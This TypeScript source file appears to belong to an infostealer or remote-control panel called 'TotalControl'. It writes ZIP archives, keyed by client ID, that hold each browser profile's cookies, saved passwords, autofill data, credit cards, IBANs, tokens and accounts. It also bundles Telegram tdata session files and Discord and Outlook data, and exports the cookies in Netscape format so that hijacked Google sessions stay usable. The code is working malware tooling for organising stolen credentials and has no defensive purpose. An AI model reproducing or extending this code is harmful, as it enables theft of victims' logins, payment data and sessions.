import { deflateRawSync, inflateRawSync } from "zlib";
import type {
  ChromeAccount,
  ChromeAppInfo,
  ChromeAutofill,
  ChromeCard,
  ChromeCookie,
  ChromeIban,
  ChromePassword,
  ChromeSnapshot,
  ChromeToken,
} from "./chrome-setup.js";

type ZipEntry = { name: string; data: Buffer };

/** Read local-file entries from a simple ZIP (store / deflate, no data descriptors). */
export function readZipEntries(buf: Buffer): ZipEntry[] {
  const out: ZipEntry[] = [];
  let offset = 0;
  while (offset + 30 <= buf.length) {
    const sig = buf.readUInt32LE(offset);
    if (sig !== 0x04034b50) break;
    const method = buf.readUInt16LE(offset + 8);
    const compSize = buf.readUInt32LE(offset + 18);
    const uncompSize = buf.readUInt32LE(offset + 22);
    const nameLen = buf.readUInt16LE(offset + 26);
    const extraLen = buf.readUInt16LE(offset + 28);
    const nameStart = offset + 30;
    const dataStart = nameStart + nameLen + extraLen;
    if (dataStart + compSize > buf.length) break;
    const name = buf.subarray(nameStart, nameStart + nameLen).toString("utf8");
    const compressed = buf.subarray(dataStart, dataStart + compSize);
    let data: Buffer;
    if (method === 0) {
      data = Buffer.from(compressed);
    } else if (method === 8) {
      try {
        data = inflateRawSync(compressed);
      } catch {
        offset = dataStart + compSize;
        continue;
      }
    } else {
      offset = dataStart + compSize;
      continue;
    }
    if (uncompSize > 0 && data.length !== uncompSize) {
      // still accept; some writers leave size 0
    }
    if (name && !name.endsWith("/")) {
      out.push({ name: name.replace(/\\/g, "/"), data });
    }
    offset = dataStart + compSize;
  }
  return out;
}

/** Append binary app bundles under {@code <root>/clients/<AppName>/tdata/…}. */
export function appendClientApps(
  entries: ZipEntry[],
  root: string,
  apps: ChromeAppInfo[] | undefined,
  loadAppZip: (appId: string) => Buffer | null
): void {
  if (!apps?.length) return;
  for (const app of apps) {
    if (!app.found || !app.id) continue;
    const zipBuf = loadAppZip(app.id);
    if (!zipBuf || zipBuf.length < 4) continue;
    const folder = safeFolder(app.name || app.id);
    // Telegram session files live under tdata/; Discord/Outlook flat under clients/<Name>/
    const sub = app.id === "telegram" ? "tdata/" : "";
    const prefix = `${root}/clients/${folder}/${sub}`;
    for (const e of readZipEntries(zipBuf)) {
      const rel = e.name.replace(/^\/+/, "").replace(/\.\./g, "");
      if (!rel || rel.endsWith("/")) continue;
      entries.push({ name: prefix + rel, data: e.data });
    }
  }
}

function crc32(buf: Buffer): number {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i]!;
    for (let k = 0; k < 8; k++) {
      c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1;
    }
  }
  return (c ^ 0xffffffff) >>> 0;
}

export function buildZip(entries: ZipEntry[]): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name.replace(/\\/g, "/"), "utf8");
    const raw = entry.data;
    const compressed = deflateRawSync(raw);
    const crc = crc32(raw);
    const method = 8;

    const local = Buffer.alloc(30 + nameBuf.length);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(method, 8);
    local.writeUInt16LE(0, 10);
    local.writeUInt16LE(0, 12);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(compressed.length, 18);
    local.writeUInt32LE(raw.length, 22);
    local.writeUInt16LE(nameBuf.length, 26);
    local.writeUInt16LE(0, 28);
    nameBuf.copy(local, 30);

    const central = Buffer.alloc(46 + nameBuf.length);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0, 8);
    central.writeUInt16LE(method, 10);
    central.writeUInt16LE(0, 12);
    central.writeUInt16LE(0, 14);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(compressed.length, 20);
    central.writeUInt32LE(raw.length, 24);
    central.writeUInt16LE(nameBuf.length, 28);
    central.writeUInt16LE(0, 30);
    central.writeUInt16LE(0, 32);
    central.writeUInt16LE(0, 34);
    central.writeUInt16LE(0, 36);
    central.writeUInt32LE(0, 38);
    central.writeUInt32LE(offset, 42);
    nameBuf.copy(central, 46);

    locals.push(local, compressed);
    centrals.push(central);
    offset += local.length + compressed.length;
  }

  const centralDir = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(0, 4);
  end.writeUInt16LE(0, 6);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(centralDir.length, 12);
  end.writeUInt32LE(offset, 16);
  end.writeUInt16LE(0, 20);

  return Buffer.concat([...locals, centralDir, end]);
}

function json(data: unknown): Buffer {
  return Buffer.from(JSON.stringify(data, null, 2), "utf8");
}

/** Host-only / __Host-* must NOT get a forced leading '.' — that breaks Google sessions. */
function netscapeCookies(cookies: ChromeCookie[]): Buffer {
  const lines = [
    "# Netscape HTTP Cookie File",
    "# Generated by TotalControl",
    "# https://curl.se/docs/http-cookies.html",
    "",
  ];
  for (const c of cookies) {
    if (!c.name || !c.value) continue;
    let domain = (c.domain || "").trim();
    if (!domain) continue;
    const hostOnly =
      c.hostOnly === true ||
      c.name.startsWith("__Host-") ||
      !domain.startsWith(".");
    if (!hostOnly && !domain.startsWith(".")) domain = "." + domain;
    if (hostOnly && domain.startsWith(".")) domain = domain.slice(1);
    const path = c.path || "/";
    const exp = c.expires > 0 ? Math.floor(c.expires) : 0;
    const secure =
      c.secure || c.name.startsWith("__Host-") || c.name.startsWith("__Secure-");
    const prefix = c.httpOnly ? "#HttpOnly_" : "";
    lines.push(
      [
        prefix + domain,
        hostOnly ? "FALSE" : "TRUE",
        path,
        secure ? "TRUE" : "FALSE",
        String(exp),
        c.name,
        c.value,
      ].join("\t")
    );
  }
  return Buffer.from(lines.join("\n") + "\n", "utf8");
}

function safeFolder(name: string): string {
  return (name || "Unknown").replace(/[\\/:*?"<>|]/g, "_");
}

function writeBundle(
  entries: ZipEntry[],
  prefix: string,
  cookies: ChromeCookie[],
  autofill: ChromeAutofill[],
  passwords: ChromePassword[],
  cards: ChromeCard[],
  ibans: ChromeIban[],
  tokens: ChromeToken[],
  accounts: ChromeAccount[] = []
): void {
  const p = prefix.replace(/\/?$/, "/");
  entries.push({ name: `${p}cookies.json`, data: json(cookies) });
  entries.push({ name: `${p}cookies.txt`, data: netscapeCookies(cookies) });
  entries.push({ name: `${p}passwords.json`, data: json(passwords) });
  entries.push({ name: `${p}autofill.json`, data: json(autofill) });
  entries.push({ name: `${p}cards.json`, data: json(cards) });
  entries.push({ name: `${p}iban.json`, data: json(ibans) });
  entries.push({ name: `${p}tokens.json`, data: json(tokens) });
  entries.push({ name: `${p}accounts.json`, data: json(accounts) });
}

function browserKey(name: string | undefined | null, fallback: string): string {
  const s = (name ?? "").trim();
  return s || fallback;
}

function profileKey(name: string | undefined | null): string {
  const s = (name ?? "").trim();
  return s || "Default";
}

/** Resolve browser folder names; never return empty when data exists. */
function resolveBrowserNames(snap: ChromeSnapshot): string[] {
  const named = (snap.browsers ?? []).map((b) => b.name).filter(Boolean);
  if (named.length > 0) return [...new Set(named)];

  const fromData = [
    ...new Set(
      [
        ...(snap.cookies ?? []).map((c) => c.browser),
        ...(snap.passwords ?? []).map((p) => p.browser),
        ...(snap.autofill ?? []).map((a) => a.browser),
        ...(snap.cards ?? []).map((c) => c.browser),
        ...(snap.tokens ?? []).map((t) => t.browser),
      ]
        .map((x) => (x ?? "").trim())
        .filter(Boolean)
    ),
  ];
  if (fromData.length > 0) return fromData;

  const fromSnapBrowser = (snap.browser ?? "")
    .split(",")
    .map((s) => s.trim())
    .filter(Boolean);
  if (fromSnapBrowser.length > 0) return fromSnapBrowser;

  const hasAny =
    (snap.cookies?.length ?? 0) +
      (snap.passwords?.length ?? 0) +
      (snap.autofill?.length ?? 0) +
      (snap.cards?.length ?? 0) +
      (snap.ibans?.length ?? 0) +
      (snap.tokens?.length ?? 0) >
    0;
  return hasAny ? ["Chrome"] : [];
}

/** ZIP: Browser/Profile/{cookies,passwords,…} + clients/<App>/tdata/… + summary.json */
export function buildChromeZip(
  snap: ChromeSnapshot,
  loadAppZip?: (appId: string) => Buffer | null
): { buffer: Buffer; filename: string } {
  const stamp = new Date(snap.updatedAt || Date.now())
    .toISOString()
    .replace(/[:.]/g, "-")
    .slice(0, 19);
  const root = `browsers-${safeFolder(snap.clientId)}-${stamp}`;
  const entries: ZipEntry[] = [];

  const fallbackBrowser = "Chrome";
  const cookies = (snap.cookies ?? []).filter((c) => c.name && c.value);
  const autofill = snap.autofill ?? [];
  const passwords = snap.passwords ?? [];
  const cards = snap.cards ?? [];
  const ibans = snap.ibans ?? [];
  const tokens = snap.tokens ?? [];
  const accounts = snap.accounts ?? [];

  const browserNames = resolveBrowserNames(snap);
  const singleBrowser = browserNames.length === 1 ? browserNames[0]! : fallbackBrowser;

  for (const browser of browserNames) {
    const matchBrowser = (name: string | undefined) =>
      browserKey(name, singleBrowser) === browser;

    const bCookies = cookies.filter((c) => matchBrowser(c.browser));
    const bAuto = autofill.filter((a) => matchBrowser(a.browser));
    const bPwd = passwords.filter((p) => matchBrowser(p.browser));
    const bCards = cards.filter((c) => matchBrowser(c.browser));
    const bIbans = ibans.filter((i) => matchBrowser(i.browser));
    const bTokens = tokens.filter((t) => matchBrowser(t.browser));
    const bAccounts = accounts.filter((a) => matchBrowser(a.browser));

    const profiles = [
      ...new Set(
        [
          ...bCookies.map((c) => profileKey(c.profile)),
          ...bPwd.map((p) => profileKey(p.profile)),
          ...bAuto.map((a) => profileKey(a.profile)),
          ...bCards.map((c) => profileKey(c.profile)),
          ...bTokens.map((t) => profileKey(t.profile)),
          ...bAccounts.map((a) => profileKey(a.profile)),
          ...(snap.profiles ?? []).map((p) => {
            // "Chrome/Default" or plain "Default"
            const slash = p.lastIndexOf("/");
            const prof = slash >= 0 ? p.slice(slash + 1) : p;
            const br = slash >= 0 ? p.slice(0, slash) : "";
            if (br && browserKey(br, singleBrowser) !== browser) return "";
            return profileKey(prof);
          }),
        ].filter(Boolean)
      ),
    ];
    if (profiles.length === 0) profiles.push("Default");

    for (const profile of profiles) {
      writeBundle(
        entries,
        `${root}/${safeFolder(browser)}/${safeFolder(profile)}`,
        bCookies.filter((c) => profileKey(c.profile) === profile),
        bAuto.filter((a) => profileKey(a.profile) === profile),
        bPwd.filter((p) => profileKey(p.profile) === profile),
        bCards.filter((c) => profileKey(c.profile) === profile),
        bIbans.filter((i) => profileKey(i.profile) === profile),
        bTokens.filter((t) => profileKey(t.profile) === profile),
        bAccounts.filter((a) => profileKey(a.profile) === profile)
      );
    }
  }

  if (loadAppZip) {
    appendClientApps(entries, root, snap.apps, loadAppZip);
  }

  entries.push({
    name: `${root}/summary.json`,
    data: json({
      clientId: snap.clientId,
      updatedAt: snap.updatedAt,
      exportDir: snap.exportDir ?? "",
      browsers:
        snap.browsers?.length
          ? snap.browsers
          : browserNames.map((name) => ({
              name,
              profiles: 0,
              cookies: cookies.filter((c) => browserKey(c.browser, singleBrowser) === name).length,
              passwords: passwords.filter((p) => browserKey(p.browser, singleBrowser) === name).length,
              autofill: autofill.filter((a) => browserKey(a.browser, singleBrowser) === name).length,
            })),
      apps: snap.apps ?? [],
      profiles: snap.profiles,
      stats: snap.stats,
      error: snap.error ?? "",
    }),
  });

  return { buffer: buildZip(entries), filename: `${root}.zip` };
}
